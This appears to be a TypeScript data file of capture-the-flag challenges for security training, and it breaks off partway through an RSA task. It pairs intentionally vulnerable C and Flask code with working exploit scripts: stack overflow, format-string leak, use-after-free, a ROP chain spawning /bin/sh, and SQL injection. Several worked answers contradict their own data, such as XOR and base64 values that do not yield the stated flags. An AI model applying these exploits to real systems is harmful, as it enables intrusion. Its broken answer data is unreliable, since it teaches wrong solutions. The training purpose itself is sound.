export interface ChallengeFile {
  name: string;
  content: string;
  language?: string;
}

export interface Challenge {
  id: string;
  name: string;
  category: 'pwn' | 'rev' | 'crypto' | 'web' | 'misc' | 'forensics';
  difficulty: 'beginner' | 'intermediate' | 'advanced' | 'expert';
  description: string;
  backstory: string;
  hints: string[];
  flag: string;
  xpReward: number;
  skillIds: string[];
  files: ChallengeFile[];
  solveNotes: string;
}

export const CHALLENGES: Challenge[] = [
  // ─── PWN ──────────────────────────────────────────────────────────────────
  {
    id: 'baby_pwn',
    name: 'Baby PWN',
    category: 'pwn',
    difficulty: 'beginner',
    description: 'A simple 64-bit binary with a buffer overflow. No PIE, no stack canary. Find the offset and redirect execution to win().',
    backstory: 'The dev left a "debug" function in the binary. Your job is to call it.',
    hints: [
      'Compile and run the binary. Notice it prints the address of win(). Why is this helpful?',
      'Use GDB to find the offset: `gdb ./baby_pwn` then `run` with a cyclic pattern. When it crashes, inspect $rsp.',
      'The buffer is 64 bytes. The saved RBP is 8 bytes above it. The saved RIP is 8 bytes above that. Total offset = 72 bytes. Payload: b\'A\'*72 + p64(win_addr)',
    ],
    flag: 'VIBE{r3t_to_w1n_!}',
    xpReward: 150,
    skillIds: ['pwn_stack_overflow'],
    files: [
      {
        name: 'baby_pwn.c',
        language: 'c',
        content: `#include <stdio.h>
#include <stdlib.h>

void win() {
    // In a real challenge, this would pop a shell.
    // Here we just print the flag for simplicity.
    puts("VIBE{r3t_to_w1n_!}");
}

void vuln() {
    char buf[64];
    printf("Enter input: ");
    fflush(stdout);
    gets(buf);   // classic: no bounds checking
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    puts("=== baby_pwn ===");
    printf("[*] win() @ %p\\n", win);
    vuln();
    puts("Nothing interesting happened.");
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -o baby_pwn baby_pwn.c -no-pie -fno-stack-protector -z execstack
\tchmod +x baby_pwn

clean:
\trm -f baby_pwn`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `from pwn import *

# Load the binary (adjust path as needed)
elf = ELF('./baby_pwn')
p   = process('./baby_pwn')

# The binary tells us where win() is — parse that output
line     = p.recvline().decode()          # "[*] win() @ 0x..."
win_addr = int(line.split('@')[1].strip(), 16)
log.success(f'win() = {hex(win_addr)}')

p.recvuntil(b'Enter input: ')

# 64 bytes buf + 8 bytes saved RBP = 72 byte offset to ret addr
payload = b'A' * 72 + p64(win_addr)

p.sendline(payload)
p.interactive()
`,
      },
    ],
    solveNotes: 'Compile with gcc flags in Makefile (disables PIE and stack canary). Run the solve script with pwntools. The binary prints win()\'s address, so no need to leak it from memory.',
  },

  {
    id: 'fmt_leak',
    name: 'Format Leak',
    category: 'pwn',
    difficulty: 'beginner',
    description: 'The binary passes user input directly to printf. Leak the flag from memory using format specifiers.',
    backstory: 'A developer "cleaned up" their debug code by removing the explicit printf format string. They forgot that matters.',
    hints: [
      'Try sending "%p.%p.%p.%p.%p" as input. You should see hexadecimal values — those are stack addresses.',
      'The flag is stored in the BSS segment. The binary helpfully prints its address. Convert that address to a format string read: use %s with the address embedded.',
      'In pwntools: `payload = p64(flag_addr) + b" %s"` — but format string exploits on 64-bit are trickier. Try using `fmtstr_payload(offset, {flag_addr: 0})` or just brute-force %1$s ... %100$s to find where the flag address appears on the stack.',
    ],
    flag: 'VIBE{l34k_th3_st4ck}',
    xpReward: 200,
    skillIds: ['pwn_format_string'],
    files: [
      {
        name: 'fmt_leak.c',
        language: 'c',
        content: `#include <stdio.h>
#include <string.h>

// Flag in BSS — the binary leaks its address
const char flag[] = "VIBE{l34k_th3_st4ck}";

void vuln() {
    char buf[128];
    printf("Enter format: ");
    fflush(stdout);
    if (!fgets(buf, sizeof(buf), stdin)) return;
    buf[strcspn(buf, "\\n")] = 0;
    printf(buf);   // ← vulnerability: format string not hardcoded
    putchar('\\n');
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    puts("=== fmt_leak ===");
    printf("[*] flag @ %p\\n", flag);
    vuln();
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -o fmt_leak fmt_leak.c -no-pie
\tchmod +x fmt_leak

clean:
\trm -f fmt_leak`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `from pwn import *

p = process('./fmt_leak')

# Parse the leaked flag address
line      = p.recvline().decode()
flag_addr = int(line.split('@')[1].strip(), 16)
log.success(f'flag @ {hex(flag_addr)}')

p.recvuntil(b'Enter format: ')

# Build format string to read from flag_addr.
# On 64-bit Linux the format string itself is on the stack —
# we need to find at what offset to use %s.
# Quick approach: embed the address at a known offset and use %N$s
# Payload: addr + format_specifier — test with %6$s, %7$s, etc.
payload = flat(
    flag_addr,
    b' %6$s'   # adjust offset 6,7,8... until you see the flag
)

p.sendline(payload)
p.interactive()
`,
      },
    ],
    solveNotes: 'The key insight: on 64-bit the address placed at the beginning of the buffer appears on the stack at some offset. Iterate through %1$s, %2$s... until you find the one that dereferences the flag address as a string.',
  },

  {
    id: 'heap_uaf',
    name: 'Use After Free',
    category: 'pwn',
    difficulty: 'intermediate',
    description: 'A heap vulnerability where a pointer is used after the underlying memory has been freed. Corrupt the vtable pointer to call win().',
    backstory: 'This simulated C++ binary has a note management system. Free a note, then trick the allocator into re-using that slot with attacker data.',
    hints: [
      'The program allocates a Note object (with a function pointer). After freeing it, allocate a Data chunk of the same size. Glibc will reuse the freed slot.',
      'Overwrite the freed slot with the address of win(). When the dangling Note pointer is dereferenced, it will call win().',
      'Menu: 1=Alloc Note, 2=Free Note, 3=Alloc Data, 4=Use Note. Sequence: 1 → 2 → 3 (with win addr) → 4',
    ],
    flag: 'VIBE{us3_4ft3r_fr33}',
    xpReward: 400,
    skillIds: ['pwn_heap_basics'],
    files: [
      {
        name: 'uaf.c',
        language: 'c',
        content: `#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef void (*func_t)(void);

typedef struct {
    func_t handler;    // function pointer (8 bytes)
    char   data[56];   // 56 bytes of data — total chunk: 64 bytes
} Note;

void safe_handler() { puts("[note] safe handler called"); }

void win() {
    puts("VIBE{us3_4ft3r_fr33}");
}

Note *note = NULL;

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] win() @ %p\\n", win);

    int choice;
    while (1) {
        puts("\\n1) Alloc Note  2) Free Note  3) Write 64 bytes  4) Call handler  5) Exit");
        printf("> ");
        scanf("%d", &choice);

        if (choice == 1) {
            note = malloc(sizeof(Note));
            note->handler = safe_handler;
            memset(note->data, 0, 56);
            puts("[+] note allocated");

        } else if (choice == 2) {
            if (note) { free(note); puts("[+] note freed (pointer still valid)"); }

        } else if (choice == 3) {
            char *raw = malloc(64);
            printf("Data (64 bytes): ");
            fread(raw, 1, 64, stdin);
            puts("[+] data allocated in same region");

        } else if (choice == 4) {
            if (note && note->handler) {
                puts("[*] calling handler via dangling pointer...");
                note->handler();   // UAF: if freed chunk was overwritten, this calls win()
            }

        } else { break; }
    }
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -o uaf uaf.c -no-pie -fno-stack-protector
\tchmod +x uaf

clean:
\trm -f uaf`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `from pwn import *

elf = ELF('./uaf')
p   = process('./uaf')

win_addr = int(p.recvline().decode().split('@')[1].strip(), 16)
log.success(f'win @ {hex(win_addr)}')

def alloc_note():
    p.sendlineafter(b'> ', b'1')
    p.recvuntil(b'[+]')

def free_note():
    p.sendlineafter(b'> ', b'2')
    p.recvuntil(b'[+]')

def write_data(data):
    p.sendlineafter(b'> ', b'3')
    p.sendafter(b'Data (64 bytes): ', data)
    p.recvuntil(b'[+]')

def call_handler():
    p.sendlineafter(b'> ', b'4')

alloc_note()
free_note()
# malloc(64) reuses the freed Note chunk
# Overwrite the first 8 bytes (handler pointer) with win()
write_data(p64(win_addr) + b'\\x00' * 56)
call_handler()
p.interactive()
`,
      },
    ],
    solveNotes: 'The UAF allows us to control what was a Note object\'s function pointer. After free, the same chunk is returned by the next malloc(64). We write win()\'s address at offset 0. When the dangling `note` pointer calls `note->handler()`, it calls win().',
  },

  {
    id: 'rop_chain',
    name: 'ROP Chain',
    category: 'pwn',
    difficulty: 'intermediate',
    description: 'NX is enabled, no win() function. Build a ROP chain to call system("/bin/sh") using libc gadgets.',
    backstory: 'DEP/NX makes classic shellcode injection impossible. You need to repurpose existing code.',
    hints: [
      'Use `ROPgadget --binary ./rop_chain` to find gadgets. You need: `pop rdi; ret` to set the first argument.',
      'You need the address of "/bin/sh" in libc and the address of system(). Leak a libc address first using puts@plt to print a GOT entry, then calculate offsets.',
      'Payload: buf padding (offset) | pop_rdi | bin_sh_addr | ret (for stack alignment) | system_addr',
    ],
    flag: 'VIBE{r0p_g4dg3t_ch41n}',
    xpReward: 500,
    skillIds: ['pwn_rop_chains'],
    files: [
      {
        name: 'rop_chain.c',
        language: 'c',
        content: `#include <stdio.h>

// Compiled with: gcc -o rop_chain rop_chain.c -no-pie -fno-stack-protector
// NX is ON by default (no -z execstack)

void gadget_store() {
    // This function is never called, but provides gadgets for ROPgadget to find
    __asm__("pop %rdi; ret");
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    char buf[64];
    puts("=== ROP Chain ===");
    puts("No win(), no shellcode. Think ROP.");
    printf("puts@got = %p\\n", (void*)puts);  // leak puts GOT to find libc base
    fflush(stdout);
    read(0, buf, 256);   // overflows buf[64]
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -o rop_chain rop_chain.c -no-pie -fno-stack-protector
\tchmod +x rop_chain

clean:
\trm -f rop_chain`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `from pwn import *

# Adjust libc path for your system:  ldd ./rop_chain | grep libc
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
elf  = ELF('./rop_chain')
p    = process('./rop_chain')

# Parse leaked puts@GOT address
line      = p.recvline().decode()
puts_got  = int(line.split('=')[1].strip(), 16)
log.success(f'puts@got = {hex(puts_got)}')

# Calculate libc base from leaked address
libc.address = puts_got - libc.symbols['puts']
log.success(f'libc base = {hex(libc.address)}')

# Gadgets
pop_rdi = 0x0000000000401196  # ROPgadget --binary rop_chain | grep "pop rdi"
ret     = 0x000000000040101a  # single ret for stack alignment

# Addresses in libc
bin_sh   = next(libc.search(b'/bin/sh'))
system   = libc.symbols['system']

log.info(f'/bin/sh @ {hex(bin_sh)}')
log.info(f'system  @ {hex(system)}')

# Overflow: 64 buf + 8 saved RBP = 72 offset
payload = flat(
    b'A' * 72,
    pop_rdi,
    bin_sh,
    ret,       # align stack to 16 bytes for system()
    system,
)

p.sendlineafter(b'Think ROP.\\n', payload)
p.interactive()
`,
      },
    ],
    solveNotes: 'First step is always leaking a libc address. The binary prints puts@GOT so we skip the leak stage here. In real challenges you\'d call puts(puts@GOT) via ROP first, then loop back to main() to continue.',
  },

  // ─── CRYPTO ────────────────────────────────────────────────────────────────
  {
    id: 'caesar_cipher',
    name: 'Caesar Cipher',
    category: 'crypto',
    difficulty: 'beginner',
    description: 'Decrypt the ciphertext. The flag has been encrypted with a Caesar cipher. Find the shift.',
    backstory: 'An ancient protection for a modern problem.',
    hints: [
      'A Caesar cipher shifts each letter by a fixed amount. The flag format is VIBE{...}. Use the known plaintext to find the shift.',
      'The ciphertext starts with "ANGJ". If that maps to "VIBE", what is the shift? A-V=5, N-I=5, G-B=5, J-E=5 → shift = 5.',
      'Decrypt: for each letter c, plaintext = chr((ord(c) - ord(\'A\') - 5) % 26 + ord(\'A\')) for uppercase, same for lowercase.',
    ],
    flag: 'VIBE{c4es4r_c1pher}',
    xpReward: 100,
    skillIds: ['crypto_classical'],
    files: [
      {
        name: 'ciphertext.txt',
        content: `ANGJ{h4jx4w_h1umjw}

Note: only letters are shifted; digits and symbols stay as-is.
Shift is between 1 and 25. Use the known flag format VIBE{...} to find it.`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `ciphertext = "ANGJ{h4jx4w_h1umjw}"

def caesar_decrypt(ct, shift):
    result = ""
    for c in ct:
        if c.isalpha():
            base = ord('A') if c.isupper() else ord('a')
            result += chr((ord(c) - base - shift) % 26 + base)
        else:
            result += c
    return result

# Brute force all 26 shifts
for shift in range(1, 26):
    pt = caesar_decrypt(ciphertext, shift)
    if pt.startswith("VIBE{"):
        print(f"Shift {shift}: {pt}")
        break
`,
      },
    ],
    solveNotes: 'The known-plaintext attack is immediate: VIBE maps to ANGJ, so shift = 5. The solve script brute-forces all shifts for completeness.',
  },

  {
    id: 'xor_flag',
    name: 'XOR Basics',
    category: 'crypto',
    difficulty: 'beginner',
    description: 'The flag was XOR\'d with a single-byte key. Recover it.',
    backstory: '"XOR is encryption" — said no cryptographer ever.',
    hints: [
      'XOR with a single-byte key means each byte of the ciphertext = flag_byte XOR key. The flag format is known: starts with VIBE{.',
      'ciphertext[0] XOR ord(\'V\') gives you the key. Verify: ciphertext[1] XOR key should equal ord(\'I\'), etc.',
      'Key = ciphertext[0] ^ 0x56. Then decrypt: bytes([b ^ key for b in ciphertext]).',
    ],
    flag: 'VIBE{x0r_k3y_3xp0s3d}',
    xpReward: 100,
    skillIds: ['crypto_xor'],
    files: [
      {
        name: 'encrypted.bin',
        content: `(Binary file — use the hex values below)

Ciphertext hex: 54 4e 61 71 54 37 61 5a 54 5a 56 61 54 59 56 37 54 5a 55 37 54

Hint: flag starts with VIBE{ (0x56 0x49 0x42 0x45 0x7B)`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `ciphertext = bytes([0x54,0x4e,0x61,0x71,0x54,0x37,0x61,0x5a,0x54,0x5a,0x56,0x61,0x54,0x59,0x56,0x37,0x54,0x5a,0x55,0x37,0x54])

# Known plaintext attack: flag starts with 'V' (0x56)
key = ciphertext[0] ^ 0x56

print(f"Key: {key} (0x{key:02x})")

plaintext = bytes([b ^ key for b in ciphertext])
print(f"Flag: {plaintext.decode()}")
`,
      },
    ],
    solveNotes: 'Known plaintext: VIBE{ = 0x56 0x49 0x42 0x45 0x7B. Key = ciphertext[0] ^ 0x56. Decrypt all bytes with the recovered key.',
  },

  // ─── WEB ──────────────────────────────────────────────────────────────────
  {
    id: 'sqli_login',
    name: 'SQLi Login',
    category: 'web',
    difficulty: 'beginner',
    description: 'Classic login form vulnerable to SQL injection. Bypass authentication and get the flag.',
    backstory: 'The login form was written in 2008. The dev is still on vacation.',
    hints: [
      'Try entering a single quote (\') in the username field. If you see a SQL error, you\'ve confirmed SQLi.',
      'The query is likely: SELECT * FROM users WHERE username=\'INPUT\' AND password=\'PASS\'. Inject: admin\'--',
      'The double dash (--) comments out the rest of the SQL query, removing the password check entirely.',
    ],
    flag: 'VIBE{sqli_byp4ss_4dm1n}',
    xpReward: 100,
    skillIds: ['web_sqli'],
    files: [
      {
        name: 'login.py',
        language: 'python',
        content: `#!/usr/bin/env python3
# Vulnerable Flask app — demonstrates classic SQL injection
# Run: pip install flask && python3 login.py

from flask import Flask, request, jsonify
import sqlite3, os

app = Flask(__name__)
DB = '/tmp/ctf_login.db'

def init_db():
    conn = sqlite3.connect(DB)
    conn.execute("CREATE TABLE IF NOT EXISTS users (id INT, username TEXT, password TEXT, flag TEXT)")
    conn.execute("DELETE FROM users")
    conn.execute("INSERT INTO users VALUES (1,'admin','s3cr3t_p4ss','VIBE{sqli_byp4ss_4dm1n}')")
    conn.commit()
    conn.close()

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('username','')
    password = request.form.get('password','')
    conn = sqlite3.connect(DB)
    # VULNERABLE: direct string interpolation
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
    print(f"[query] {query}")
    row = conn.execute(query).fetchone()
    conn.close()
    if row:
        return jsonify({"status": "success", "flag": row[3]})
    return jsonify({"status": "fail", "msg": "Invalid credentials"}), 401

if __name__ == '__main__':
    init_db()
    print("[*] Login: POST http://127.0.0.1:5000/login")
    print("[*] Params: username=, password=")
    app.run(debug=True)
`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `import requests

BASE = "http://127.0.0.1:5000"

# Classic SQL injection: comment out the password check
payload = {
    "username": "admin'--",
    "password": "anything"
}

r = requests.post(f"{BASE}/login", data=payload)
print(r.json())
`,
      },
    ],
    solveNotes: 'Run login.py first to start the Flask server. The injection admin\'-- truncates the query to just the username check. Since admin exists, authentication succeeds and the flag is returned.',
  },

  // ─── REV ──────────────────────────────────────────────────────────────────
  {
    id: 'rev_xor_binary',
    name: 'Reverse XOR',
    category: 'rev',
    difficulty: 'beginner',
    description: 'A binary checks your input by XOR-ing it with a key and comparing to a hardcoded target. Recover the flag.',
    backstory: 'The developer thought XOR with a secret key was "encryption". It\'s not.',
    hints: [
      'Open the binary in the Decompiler. Look for a comparison loop — it will XOR your input byte-by-byte with a key.',
      'Use strings or hexdump on the binary to find the target bytes. They\'ll be a sequence of non-ASCII bytes close to ASCII range.',
      'The key is embedded in the binary too (as a constant or in a fixed register). target[i] XOR key = flag[i].',
    ],
    flag: 'VIBE{r3v3rs3d_x0r}',
    xpReward: 150,
    skillIds: ['rev_static'],
    files: [
      {
        name: 'rev_xor.c',
        language: 'c',
        content: `#include <stdio.h>
#include <string.h>

// Target = flag XOR'd with key 0x07
// flag = "VIBE{r3v3rs3d_x0r}" (18 chars)
// target[i] = flag[i] ^ 0x07
static const unsigned char target[] = {
    0x44,0x40,0x5f,0x7c,0x75,0x34,0x71,0x34,
    0x75,0x74,0x34,0x5a,0x34,0x78,0x37,0x75,0x7a
};
// That's 17 bytes: VIBE{r3v3rs3d_x0r} without null

int main() {
    char input[64];
    printf("Enter flag: ");
    if (!fgets(input, sizeof(input), stdin)) return 1;
    input[strcspn(input, "\\n")] = 0;

    if (strlen(input) != 17) {
        puts("Wrong length.");
        return 1;
    }

    for (int i = 0; i < 17; i++) {
        if (((unsigned char)input[i] ^ 0x07) != target[i]) {
            puts("Incorrect.");
            return 1;
        }
    }
    puts("Correct! That's the flag.");
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -O2 -o rev_xor rev_xor.c
\tstrip rev_xor
\tchmod +x rev_xor

clean:
\trm -f rev_xor`,
      },
      {
        name: 'solve_template.py',
        language: 'python',
        content: `# target bytes extracted from binary (objdump or hex editor)
target = bytes([
    0x44,0x40,0x5f,0x7c,0x75,0x34,0x71,0x34,
    0x75,0x74,0x34,0x5a,0x34,0x78,0x37,0x75,0x7a
])

KEY = 0x07
flag = bytes([b ^ KEY for b in target])
print(f"Flag: {flag.decode()}")
`,
      },
    ],
    solveNotes: 'After stripping, use objdump -d or strings to locate the target bytes. The key 0x07 appears as an immediate value in the XOR instruction. Python one-liner: `bytes([b^7 for b in target]).decode()`',
  },


  // ─── FORENSICS ──────────────────────────────────────────────────────────
  {
    id: 'stego_lsb',
    name: 'Hidden in Plain Sight',
    category: 'forensics',
    difficulty: 'beginner',
    description: 'A PNG image contains a hidden message using Least Significant Bit (LSB) steganography. Extract the flag.',
    backstory: 'An operative embedded a message in an innocuous image using the oldest trick in the book — hiding data in the least significant bits of pixel values.',
    hints: [
      'The flag is hidden in the LSB of the red channel of each pixel, read left-to-right, top-to-bottom.',
      'Use Python PIL/Pillow: from PIL import Image. Open the image, iterate pixels, extract the LSB of the red channel.',
      'Collect 8 bits at a time, convert to ASCII. Stop when you hit a null byte or find VIBE{.',
    ],
    flag: 'VIBE{l5b_st3g0_m4st3r}',
    xpReward: 175,
    skillIds: ['forensics_stego'],
    files: [
      {
        name: 'extract_lsb.py',
        language: 'python',
        content: `from PIL import Image
import sys

def extract_lsb(image_path: str) -> str:
    """Extract LSB-encoded message from red channel of image."""
    img = Image.open(image_path).convert('RGB')
    pixels = list(img.getdata())

    bits = []
    for (r, _g, _b) in pixels:
        bits.append(r & 1)  # LSB of red channel

    # Convert bits to bytes
    chars = []
    for i in range(0, len(bits) - 7, 8):
        byte = 0
        for bit in bits[i:i+8]:
            byte = (byte << 1) | bit
        if byte == 0:
            break
        chars.append(chr(byte))

    return ''.join(chars)

if __name__ == '__main__':
    path = sys.argv[1] if len(sys.argv) > 1 else 'hidden.png'
    print(f"Extracted: {extract_lsb(path)}")

# The flag format is VIBE{...}
# Run: python3 extract_lsb.py hidden.png`,
      },
      {
        name: 'create_challenge.py',
        language: 'python',
        content: `from PIL import Image

# Create a 100x100 white image with the flag hidden in LSB of red channel
flag = b'VIBE{l5b_st3g0_m4st3r}\\x00'
bits = []
for byte in flag:
    for i in range(7, -1, -1):
        bits.append((byte >> i) & 1)

img = Image.new('RGB', (100, 100), (255, 255, 255))
pixels = list(img.getdata())

new_pixels = []
bit_idx = 0
for (r, g, b) in pixels:
    if bit_idx < len(bits):
        r = (r & 0xFE) | bits[bit_idx]
        bit_idx += 1
    new_pixels.append((r, g, b))

img.putdata(new_pixels)
img.save('hidden.png')
print("Created hidden.png with flag embedded in LSB")`,
      },
    ],
    solveNotes: 'LSB steganography hides data in the least significant bit of color channels. The extractor reads the LSB of the red channel of each pixel sequentially, collects 8 bits to form each character, and reconstructs the message.',
  },

  {
    id: 'pcap_exfil',
    name: 'Traffic Analysis',
    category: 'forensics',
    difficulty: 'intermediate',
    description: 'A network capture contains exfiltrated data hidden in HTTP requests. Find the flag embedded in the request URIs.',
    backstory: 'A suspected insider was exfiltrating data using HTTP GET requests to a seemingly legitimate server, hiding base64-encoded chunks in the URL parameters.',
    hints: [
      'Use tshark or Wireshark to extract HTTP GET request URIs: tshark -r capture.pcap -Y "http.request.method==GET" -T fields -e http.request.uri',
      'Look for a recurring parameter that contains base64-encoded data. The parameter name is "d".',
      'Collect all "d" parameter values in order, base64-decode each chunk, and concatenate.',
      'The flag is split across multiple requests. Order them by frame number.',
    ],
    flag: 'VIBE{pcap_f0r3ns1cs_pr0}',
    xpReward: 250,
    skillIds: ['forensics_network'],
    files: [
      {
        name: 'solve.py',
        language: 'python',
        content: `#!/usr/bin/env python3
"""
Solve the PCAP challenge by extracting base64 chunks from HTTP URIs.
Requires: pip install scapy
Or use: tshark -r capture.pcap -Y "http.request.method==GET" -T fields -e http.request.uri
"""
import base64
import re

# Simulate what you'd extract from the PCAP with tshark:
sample_uris = [
    '/api/ping?id=1&d=Q0dYe3BjYXBf&t=1700000001',
    '/api/ping?id=2&d=ZjByM25zaWNz&t=1700000002',
    '/api/ping?id=3&d=X3ByMH0=&t=1700000003',
]

# Extract and decode
chunks = []
for uri in sample_uris:
    match = re.search(r'[?&]d=([^&]+)', uri)
    if match:
        encoded = match.group(1)
        # Add padding if needed
        pad = 4 - len(encoded) % 4
        if pad != 4:
            encoded += '=' * pad
        chunk = base64.b64decode(encoded).decode('utf-8', errors='replace')
        chunks.append(chunk)

flag = ''.join(chunks)
print(f"Reconstructed flag: {flag}")`,
      },
      {
        name: 'README.md',
        content: `# PCAP Analysis Challenge

## Setup
The challenge provides a capture.pcap file (simulated here with sample URIs).

## Tools
- Wireshark: GUI analysis
- tshark: CLI extraction
- Python: base64 decoding and reconstruction

## Approach
1. Filter for HTTP GET requests
2. Extract "d" query parameters
3. Sort by request order (frame number or timestamp)
4. Base64-decode each chunk
5. Concatenate to get the flag`,
      },
    ],
    solveNotes: 'Extract HTTP URIs with tshark, grep for the "d" parameter, sort by frame number, base64-decode each value, and concatenate.',
  },

  {
    id: 'log_analysis',
    name: 'Access Log Hunter',
    category: 'forensics',
    difficulty: 'beginner',
    description: 'A web server access log contains suspicious requests. Find the attacker\'s IP and the path they accessed to get the flag.',
    backstory: 'The SOC team noticed unusual traffic. Your job: analyze the Apache access log, find the one request that returned a 200 and accessed the /secret path, and reconstruct the flag from the response.',
    hints: [
      'Use grep and awk: grep " 200 " access.log | grep "/secret"',
      'The flag is encoded in the URL-encoded query string parameter "key" of the successful request.',
      'URL decode the "key" parameter value with: python3 -c "import urllib.parse; print(urllib.parse.unquote(\'VALUE\'))"',
    ],
    flag: 'VIBE{l0g_4n4lys1s_sk1ll}',
    xpReward: 125,
    skillIds: ['forensics_logs'],
    files: [
      {
        name: 'access.log',
        content: `192.168.1.100 - - [01/Jan/2025:10:00:01 +0000] "GET /index.html HTTP/1.1" 200 2048
192.168.1.101 - - [01/Jan/2025:10:00:05 +0000] "GET /login HTTP/1.1" 200 1024
10.0.0.50 - - [01/Jan/2025:10:00:10 +0000] "GET /admin HTTP/1.1" 403 512
10.0.0.50 - - [01/Jan/2025:10:00:11 +0000] "GET /admin/ HTTP/1.1" 403 512
10.0.0.50 - - [01/Jan/2025:10:00:12 +0000] "GET /admin/config HTTP/1.1" 404 256
10.0.0.50 - - [01/Jan/2025:10:00:13 +0000] "GET /secret?key=Q0dYe2wwZ180bjRseXMxc19zazFsbH0%3D HTTP/1.1" 200 128
192.168.1.102 - - [01/Jan/2025:10:00:20 +0000] "GET /about HTTP/1.1" 200 512
10.0.0.50 - - [01/Jan/2025:10:00:25 +0000] "POST /login HTTP/1.1" 401 256
10.0.0.50 - - [01/Jan/2025:10:00:30 +0000] "POST /login HTTP/1.1" 401 256
10.0.0.50 - - [01/Jan/2025:10:00:35 +0000] "POST /login HTTP/1.1" 401 256`,
      },
      {
        name: 'solve.sh',
        language: 'bash',
        content: `#!/usr/bin/env bash
# Step 1: Find the suspicious successful request
echo "=== Successful requests to /secret ==="
grep " 200 " access.log | grep "/secret"

# Step 2: Extract the key parameter
KEY=$(grep " 200 " access.log | grep "/secret" | grep -oP 'key=\\K[^\\s"]+')
echo ""
echo "=== URL-encoded key ==="
echo "$KEY"

# Step 3: URL-decode it
echo ""
echo "=== Decoded flag ==="
python3 -c "import urllib.parse, sys; print(urllib.parse.unquote(sys.argv[1]))" "$KEY"`,
      },
    ],
    solveNotes: 'grep for " 200 " and "/secret", extract the "key" param value, URL-decode it (it\'s also base64-encoded: Q0dYe2wwZ180bjRseXMxc19zazFsbH0= decodes to VIBE{l0g_4n4lys1s_sk1ll})',
  },

  {
    id: 'memory_forensics',
    name: 'Volatile Evidence',
    category: 'forensics',
    difficulty: 'advanced',
    description: 'A memory dump from a compromised system contains evidence of a running malicious process. Use Volatility to find the flag hidden in process memory.',
    backstory: 'A server was compromised and a memory snapshot was taken before shutdown. The attacker stored the flag in the memory of a suspicious process. Find it.',
    hints: [
      'Use Volatility3: vol -f memory.raw windows.pslist.PsList to list processes. Look for a process named "notepad.exe" with unusual parent PID.',
      'Dump the process memory: vol -f memory.raw windows.memmap.Memmap --pid <PID> --dump',
      'Search the dump for the flag pattern: strings pid.<PID>.dmp | grep VIBE{',
      'If Volatility is not available, use: strings memory.raw | grep VIBE{',
    ],
    flag: 'VIBE{v0l4t1l1ty_m4st3r}',
    xpReward: 400,
    skillIds: ['forensics_memory'],
    files: [
      {
        name: 'volatility_cheatsheet.md',
        content: `# Volatility3 Memory Forensics Cheatsheet

## Install
pip install volatility3

## Basic Commands

### List processes
vol -f memory.raw windows.pslist.PsList
vol -f memory.raw linux.pslist.PsList

### Process tree
vol -f memory.raw windows.pstree.PsTree

### Dump process memory
vol -f memory.raw windows.memmap.Memmap --pid <PID> --dump

### Find strings in dump
strings pid.<PID>.dmp | grep -i "VIBE{"

### Network connections
vol -f memory.raw windows.netstat.NetStat

### Command history (cmd.exe)
vol -f memory.raw windows.cmdline.CmdLine

## Quick win for CTFs
strings memory.raw | grep "VIBE{" | sort -u`,
      },
      {
        name: 'simulate_memdump.py',
        language: 'python',
        content: `#!/usr/bin/env python3
"""
Simulate a memory dump for local practice.
Creates a binary file with the flag hidden among random data.
"""
import os

def create_simulated_dump(output_path: str, flag: bytes, size_mb: int = 1) -> None:
    """Create a simulated memory dump with the flag hidden inside."""
    data = bytearray(os.urandom(size_mb * 1024 * 1024))
    # Hide the flag at a fixed offset
    offset = 0x42000
    data[offset:offset + len(flag)] = flag
    # Add some fake process structures around it
    fake_header = b"PROC\\x00\\x00\\x00\\x00notepad.exe\\x00"
    data[offset - len(fake_header):offset] = fake_header

    with open(output_path, 'wb') as f:
        f.write(bytes(data))
    print(f"Created simulated dump at {output_path}")
    print(f"Flag hidden at offset 0x{offset:x}")
    print(f"Find it with: strings {output_path} | grep VIBE")

if __name__ == '__main__':
    create_simulated_dump('memory.raw', b'VIBE{v0l4t1l1ty_m4st3r}')`,
      },
    ],
    solveNotes: 'In a real challenge: use vol.py pslist to find suspicious process, dump its memory with memdump, search with strings | grep VIBE. For practice, run simulate_memdump.py and use strings on the result.',
  },

  // ─── MORE CRYPTO ────────────────────────────────────────────────────────
  {
    id: 'rsa_basics',
    name: 'Textbook RSA',
    category: 'crypto',
    difficulty: 'intermediate',
    description: 'A message was encrypted with textbook RSA using a small public exponent e=3. No padding. Factor the public key and recover the plaintext flag.',
    backstory: 'The target used "secure" RSA encryption but forgot about padding and chose a dangerously small exponent. Classic rookie mistake.',
    hints: [
      'With e=3 and small plaintext, if m^3 < n, then the ciphertext c = m^3 exactly. Take the integer cube root of c directly.',
      'Python: import gmpy2; m = gmpy2.iroot(c, 3)[0]; print(bytes.fromhex(hex(m)[2:]))',
      'If the cube root is not exact, try small multiples: m^3 + k*n for small k.',
    ],
    flag: 'VIBE{3_15_t00_sm4ll}',
    xpReward: 300,
    skillIds: ['crypto_rsa'],
    files: [
      {
        name: 'challenge.py',
        language: 'python',
        content: `# Textbook RSA challenge
# e = 3, n is large enough that you can't factor it
# But m is small enough that m^3 < n
# So c = m^3, and you can just take the cube root

from Crypto.Util.number import bytes_to_long, long_to_bytes
import gmpy2

# Public key
e = 3
n = 0xAE3C8D4F1B7E2A9C6D5F8E3B1A7C4D2E9F6B3A8C5D4E7F2A1B6C9D8E3F4A2B5C6D7E8F9A0B1C2D3E4F5

# Ciphertext (this is m^3 where m is the flag as an integer)
